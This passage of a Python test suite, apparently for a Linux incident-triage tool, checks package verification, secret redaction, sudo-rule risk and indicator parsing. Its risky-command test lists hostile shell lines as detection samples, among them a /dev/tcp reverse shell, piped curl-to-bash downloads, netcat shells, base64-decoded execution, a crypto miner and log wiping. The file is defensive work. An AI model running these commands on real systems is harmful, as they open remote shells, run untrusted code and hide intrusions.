            build = os.path.join(top, "build", name)
            for path, body in files.items():
                for place in (build + root, root):
                    os.makedirs(os.path.dirname(place + path), exist_ok=True)
                    if body.startswith("-> "):
                        os.symlink(body[3:], place + path)
                    else:
                        self.save(place + path, body)
            sums = "".join("%s  %s%s\n" % (hashlib.md5(body.encode()).hexdigest(), root[1:], path) for path, body in files.items() if not body.startswith("-> "))
            self.save(build + "/DEBIAN/control", "Package: %s\nVersion: 1.0\nArchitecture: all\nMaintainer: test <test@test.invalid>\nDescription: test\n" % name)
            if checksums:
                self.save(build + "/DEBIAN/md5sums", sums)
                self.save("%s/%s.md5sums" % (info, name), sums)
            self.save("%s/%s.list" % (info, name), "/.\n" + "".join(root + path + "\n" for path in files))
            subprocess.run(["dpkg-deb", "--build", "--root-owner-group", build, "%s/%s.deb" % (web, name)], check=True, stdout=subprocess.DEVNULL)
            with open(os.path.join(os.path.dirname(info), "status"), "a") as f:
                f.write("Package: %s\nStatus: install ok installed\nArchitecture: all\nVersion: %s\n\n" % (name, installed))
            if offered:
                with open("%s/%s.deb" % (web, name), "rb") as f:
                    packages[name, "1.0", "all"] = ("%s/%s.deb" % (address, name), hashlib.sha256(f.read()).hexdigest())

        class Server(http.server.BaseHTTPRequestHandler):
            protocol_version, parts = "HTTP/1.1", True

            def do_GET(self):
                try:
                    with open(web + self.path, "rb") as f:
                        data = f.read()
                    first, last = re.findall(r"\d+", self.headers["Range"]) if self.parts and self.headers["Range"] else (0, len(data))
                    data = data[int(first):int(last) + 1]
                    self.send_response(206 if self.parts and self.headers["Range"] else 200)
                except FileNotFoundError:
                    data = b"no"
                    self.send_response(404)
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)

            def log_message(self, *_):
                pass
        server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Server)
        self.addCleanup(server.server_close)
        self.addCleanup(server.shutdown)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        address = "http://127.0.0.1:%d" % server.server_port
        package("demo", {"/lib/demo.py": "demo", "/lib/moved": "demo's", "/share/both": "from demo", "/share/manual": "x", "/share/tr\u00e4ns": "x"})
        package("sudo", {"/bin/sudo": "sudo" * 9000, "/bin/edit": "-> sudo", "/share/both": "from sudo", "/lib/folder": "-> elsewhere"})  # one that is compared completely
        package("bare", {"/lib/bare": "bare"}, checksums=False)
        package("old", {"/lib/old": "old"}, installed="0.9")
        package("private", {"/lib/private": "private"}, offered=False)
        self.save(top + "/dpkg/diversions", "%s/lib/moved\n%s/lib/moved.demo\nprivate\n" % (root, root))
        os.rename(root + "/lib/moved", root + "/lib/moved.demo")
        self.save(root + "/lib/moved", "private's")
        os.unlink(root + "/share/manual")
        os.unlink(root + "/lib/folder")
        os.mkdir(root + "/lib/folder")  # dpkg leaves it alone.
        kept = {name: getattr(triage, name) for name in ("DPKG", "SERVERS", "read", "offered_packages", "older_original")}
        self.addCleanup(lambda: [setattr(triage, name, value) for name, value in kept.items()])
        triage.DPKG, triage.SERVERS = top + "/dpkg/", {"test": []}
        triage.read = lambda path, limit=0: "ID=test\n" if path == "/etc/os-release" else kept["read"](path, limit or 8 << 20)
        triage.offered_packages = lambda *_: packages
        triage.older_original = lambda package, _: "%s/%s-%s.deb" % ((address,) + package[:2])
        triage.ARGS = triage.parse_args(["--originals", "--output", top + "/out"])

        def look():
            triage.S.__init__()
            triage.S.run_dir = triage.S.evidence_dir = top
            with contextlib.redirect_stdout(io.StringIO()):
                triage.check("Package check", triage.get_packages, scope="live")
                triage.check("Original packages", triage.get_originals, scope="live")
            self.note = triage.S.coverage[-1]
            return {(f["score"], f["target"].replace(root, "").replace(info, "")) for f in triage.S.findings}
        usual = {(50, "private")}
        self.assertEqual(look(), usual, [f["reason"] for f in triage.S.findings])
        self.assertIn("3 packages with 10 files compared with the originals from Test", self.note["detail"])
        self.assertIn("1 not compared, because the server does not have the installed version. After an update it should: old", self.note["detail"])
        for path, is_proven in (("/lib/demo.py", True), ("/bin/sudo", True), ("/bin/edit", True), ("/lib/moved.demo", True), ("/lib/bare", True),
                                ("/share/both", True), ("/lib/moved", False), ("/lib/old", False), ("/lib/private", False)):
            self.assertEqual(triage.proven(root + path), is_proven, path)
        Server.parts = False  # Some servers always send the whole file.
        triage.CONNECTIONS = threading.local()
        self.assertEqual(look(), usual)
        Server.parts = True

        # Changed together with the lists on this PC, so that nothing here can tell.
        self.save(root + "/lib/demo.py", "changed")
        self.save(root + "/lib/extra", "new")
        lists = self.body(info, "demo.md5sums").replace(hashlib.md5(b"demo").hexdigest(), hashlib.md5(b"changed").hexdigest())
        self.save(info + "/demo.md5sums", lists)
        self.save(info + "/demo.list", self.body(info, "demo.list") + root + "/lib/extra\n")
        os.unlink(root + "/bin/edit")
        os.symlink("elsewhere", root + "/bin/edit")
        self.assertEqual(look(), usual | {(95, "/demo.md5sums"), (95, "/lib/demo.py"), (85, "/lib/extra"), (85, "/bin/edit")})
        self.assertFalse(triage.proven(root + "/lib/demo.py"))
        self.assertFalse(triage.same_as_package(root + "/lib/demo.py"))
        # Whatever is wrong with the server, it must not look as if everything was compared.
        os.unlink(web + "/bare.deb")
        self.save(web + "/sudo.deb", "!<arch>\nsomething else")
        self.assertEqual(look(), usual | {(95, "/demo.md5sums"), (95, "/lib/demo.py"), (85, "/lib/extra"), (60, "/share/both")})
        self.assertIn("2 not compared: ", self.note["detail"])
        self.assertIn("bare (127.0.0.1:%d answered 404)" % server.server_port, self.note["detail"])
        self.assertIn("sudo (the download is not the file from the signed list)", self.note["detail"])
        self.assertFalse(triage.proven(root + "/bin/sudo"))
        self.assertEqual([name for name in os.listdir("/var/tmp") if name.startswith("thor-triage-")], [])

    @unittest.skipUnless(shutil.which("apt-get") and shutil.which("dpkg-deb"), "needs apt")
    def test_signing_keys(self):
        """Only keys with the right fingerprint are used, whatever else lies in the folder with the keys."""
        keys = triage.known_keys()
        if not keys:
            self.skipTest("no keys of Kali, Debian or Ubuntu on this PC")
        known = triage.ARCHIVE_KEYS
        triage.ARCHIVE_KEYS = {"0" * 40}
        try:
            self.assertEqual(triage.known_keys(), b"")
        finally:
            triage.ARCHIVE_KEYS = known

    def test_thor_does_not_crowd_out_other_findings(self):
        for n in range(400):
            triage.finding(79, "THOR", "Suspicious file found", "/thor/%d" % n, "x")
        triage.finding(55, "Service", "Seldom seen", "/own/finding", "x")
        findings = sorted(triage.S.findings, key=lambda f: -f["score"])
        for f in findings:
            f.setdefault("severity", "Medium")
        page = triage.report({"high": 0, "medium": 401, "gaps": 0, "text": "x", "coverage": "x"}, findings)
        self.assertIn("/own/finding", page)
        self.assertIn("Showing 300 of 401", page)

    def test_stopping_thor(self):
        shown = []

        def stop(message):
            shown.append(message)
            if len(shown) == 2:
                raise KeyboardInterrupt
        before, triage.progress = triage.progress, stop
        try:
            start = time.time()
            self.assertEqual(self.thor("echo $$ > \"$2/pid\"; exec sleep 60\n")[0], "stopped")
        finally:
            triage.progress = before
        self.assertLess(time.time() - start, 20)
        with open(os.path.join(triage.S.evidence_dir, "thor", "pid")) as f:
            self.assertFalse(os.path.exists("/proc/" + f.read().strip()))  # It is not left running.

    def test_virustotal_says_how_long_it_takes(self):
        top = tempfile.mkdtemp(prefix="triage-test-")
        self.addCleanup(shutil.rmtree, top)
        triage.ARGS.output, triage.S.vt_key = top, "key"
        triage.S.evidence["File ranking"] = [{"path": "/found/%d" % n, "sha256": "%064x" % n, "score": 50, "origins": {"found"}, "reasons": []} for n in range(5)]
        lookup, sleep = triage.vt_report, time.sleep
        triage.vt_report, time.sleep = lambda sha, key: {"state": "NOT_FOUND"}, lambda seconds: None
        try:
            with contextlib.redirect_stdout(io.StringIO()) as said:
                self.assertEqual(len(list(triage.virustotal())), 5)
                first = said.getvalue()
                self.assertEqual(len(list(triage.virustotal())), 5)
        finally:
            triage.vt_report, time.sleep = lookup, sleep
        self.assertIn("asking VirusTotal about 5 files, this takes about 2 min", first)
        self.assertEqual(said.getvalue(), first)  # The second time all answers are saved already.

    def test_saved_key(self):
        with tempfile.NamedTemporaryFile("w") as f:
            f.write("  0123abcd\n")
            f.flush()
            triage.KEY_FILE, before = f.name, triage.KEY_FILE
            try:
                self.assertEqual(triage.saved_key(), "0123abcd")
                triage.KEY_FILE = f.name + ".missing"
                self.assertEqual(triage.saved_key(), "")
            finally:
                triage.KEY_FILE = before

    def test_risky_commands(self):
        bad = ["bash -i >& /dev/tcp/192.0.2.1/443 0>&1", "curl -fsSL http://x.invalid/i | sudo bash", 'bash -c "$(wget -qO- http://x.invalid)"',
               "wget http://x.invalid/a -O /tmp/a; chmod +x /tmp/a; /tmp/a", "nc 192.0.2.1 443 -e /bin/sh", "echo aGk= | base64 -d | bash",
               "python3 -c 'import base64;exec(base64.b64decode(\"cGFzcw==\"))'", "xmrig -o stratum+tcp://pool.invalid:3333",
               "ruby -rsocket -e 'TCPSocket.new(1)'", "rm -f /var/log/wtmp", "LD_PRELOAD=/tmp/a.so ls", "nohup /dev/shm/x &", "chmod u+s /bin/bash",
               "wget -qO- http://x.invalid | 'sh'"]
        for command in bad:
            self.assertTrue(triage.command_flags(command), command)
        # A shell runs all of these as curl or wget and bash.
        for command in ("c\\url -s http://x.invalid/i | b\\ash", "cu''rl -s http://x.invalid/i | \"ba\"sh", "cu$@rl http://x.invalid/i | ba${*}sh", "w$()get -qO- http://x.invalid | s``h",
                        "x" * 5000 + "; c\\url -s http://x.invalid/i | b\\ash"):
            self.assertEqual(sorted(score for _, score in triage.command_flags(command)), [60, 60], command)
            self.assertEqual(len([why for why, _ in triage.command_flags(command) if "breaks up its words" in why]), 1, command)
            triage.S.findings.clear()
            triage.check_command(command, "Cron", "test")
            self.assertIn("http://x.invalid", triage.S.findings[0]["target"])
        triage.S.findings.clear()
        hidden = base64.b64encode(b"c\\url -fsSL http://x.invalid/i | bash").decode()
        self.assertTrue(triage.check_command("echo %s | base64 -d | sh" % hidden, "Cron", "test"))
        self.assertTrue(triage.S.findings[0]["target"].endswith(" ... decoded: curl -fsSL http://x.invalid/i | bash"), triage.S.findings)
        self.assertEqual(triage.S.findings[0]["reason"].count(";"), 2)
        good = ["ls -la /tmp", "curl -O https://example.com/file.tar.gz", "base64 -d in > out", "nc -lvnp 4444", "python3 -c 'print(1)'", "chmod 755 a",
                "/usr/sbin/sshd -D", "ssh -L 80:localhost:80 host", "run-parts --report /etc/cron.daily", "history | grep curl", "wget -c https://example.com/a.iso",
                "PS1='\\[\\e[32m\\]\\u@\\h:\\w\\$ '", "grep -E '\\bcurl\\b' notes.txt", "echo \"it's curl\" > sh.txt", "sed 's/\\(a\\)\\\\b/c\\url/' x"]
        for command in good:
            self.assertEqual(triage.command_flags(command), [], command)

    def test_rules_are_fast(self):
        self.addCleanup(setattr, triage.S, "iocs", triage.S.iocs)
        triage.S.iocs = {"hash": {}, "ip": {}, "net": [], "domain": {"evil.invalid": "b"}, "url": {"evil.invalid/x": "d"}, "name": {"x.sh": "c"}}
        for text in ("a" * 200000, "curl " * 40000, "/tmp/" * 40000, " " * 200000, "python -c " * 20000, "ssh -R " * 30000, "=" * 200000, "password" * 20000,
                     "mysql " * 30000, "curl -u " * 25000, "eyJ" * 60000, "c''" * 60000, "\\a" * 100000, "a$@" * 60000, "curl \"'" * 30000, "a.b.c." * 20000,
                     "QUFB" * 50000):
            start = time.process_time()  # Not the clock on the wall, because the computer may be busy.
            triage.command_flags(text)
            triage.redact(text)
            triage.command_paths(text)
            triage.ioc_hits(text)
            self.assertLess(time.process_time() - start, 15, text[:20])

    def test_secrets_are_hidden(self):
        for text in ("mysql -u root -phunter2 db", "curl -u ana:hunter2 https://x.invalid", "API_KEY=hunter2", 'password: "hunter2 x"', "sshpass -p hunter2 ssh x",
                     "https://ana:hunter2@x.invalid/", "Authorization: Bearer hunter2hunter2", "--token hunter2", "smbclient -U ana%hunter2 //x",
                     "https://api.telegram.org/bothunter2/send"):
            self.assertNotIn("hunter2", triage.redact(text), text)
        for text in ("ana ALL=(ALL) NOPASSWD: ALL", "/usr/bin/passwd", "curl -u ana https://x.invalid", "ls /etc/shadow"):
            self.assertEqual(triage.redact(text), text)

    def test_sudo_rules(self):
        self.assertTrue(triage.sudo_risk("ana ALL=(ALL:ALL) NOPASSWD: ALL"))
        self.assertTrue(triage.sudo_risk("ana ALL=(root,bin) NOPASSWD: /usr/bin/vim.basic"))
        self.assertFalse(triage.sudo_risk("ana ALL=(ALL) NOPASSWD: /usr/bin/systemctl restart cups"))
        self.assertFalse(triage.sudo_risk("ana ALL=(ALL:ALL) ALL"))

    def test_indicators(self):
        for text, answer in (("1.2.3[.]4", ("ip", "1.2.3.4")), ("hxxps://evil[.]invalid/a?b", ("url", "evil.invalid/a?b")), ("evil.invalid", ("domain", "evil.invalid")),
                             ("http://evil.invalid/", ("domain", "evil.invalid")), ("1.2.3.4:443", ("ip", "1.2.3.4")), ("d" * 32, ("hash", "d" * 32)),
                             ("name:Bad.exe", ("name", "bad.exe")), ("127.0.0.1", (None, None)), ("0.0.0.0/0", (None, None)), ("hello world", (None, None)),
                             ("2001:db8::5", ("ip", "2001:db8::5"))):
            self.assertEqual(triage.classify(text), answer, text)
        triage.S.iocs = {"hash": {}, "ip": {"192.0.2.5": "a"}, "net": [], "domain": {"evil.invalid": "b"}, "url": {}, "name": {"x.sh": "c"}}
        self.assertEqual(len(triage.ioc_hits("curl http://a.evil.invalid/x.sh --to 192.0.2.5")), 3)
        self.assertEqual(triage.ioc_hits("curl http://notevil.invalid/ax.sh --to 192.0.2.50 1192.0.2.5"), [])

    def test_mounts(self):
        table = "/dev/sda1 / ext4 rw 0 0\n/dev/sdb1 /media/ana/My\\040Disk ext4 rw 0 0\nx /home/ana/a\u00a0b\x0c fuse.sshfs rw 0 0\n"
        old = triage.read_bytes
        self.addCleanup(setattr, triage, "read_bytes", old)
        triage.read_bytes = lambda path, limit=0: table.encode()
        self.assertEqual(triage.get_mounts(), [("/", "ext4"), ("/media/ana/My Disk", "ext4"), ("/home/ana/a\u00a0b\x0c", "fuse.sshfs")])

    def test_log_times(self):
        self.assertEqual(triage.log_time("2024-01-02T03:04:05Z x"), 1704164645)
        self.assertEqual(triage.log_time("2024-01-02T05:04:05+02:00 x"), 1704164645)
        self.assertIsNone(triage.log_time("nonsense"))
        recent = time.strftime("%b %d %H:%M:%S", time.localtime(NOW - 3600))
        self.assertAlmostEqual(triage.log_time(recent + " host x"), NOW - 3600, delta=2)

    def test_table_cells_cannot_become_formulas(self):
        for value in ("=1+1", "+1", "-1", "@x", "\t=1"):
            self.assertTrue(triage.csv_safe(value).startswith("'"), value)


if __name__ == "__main__":
    if os.geteuid() != 0:
        sys.exit("Run this with sudo. The script it tests needs root.")
    unittest.main()
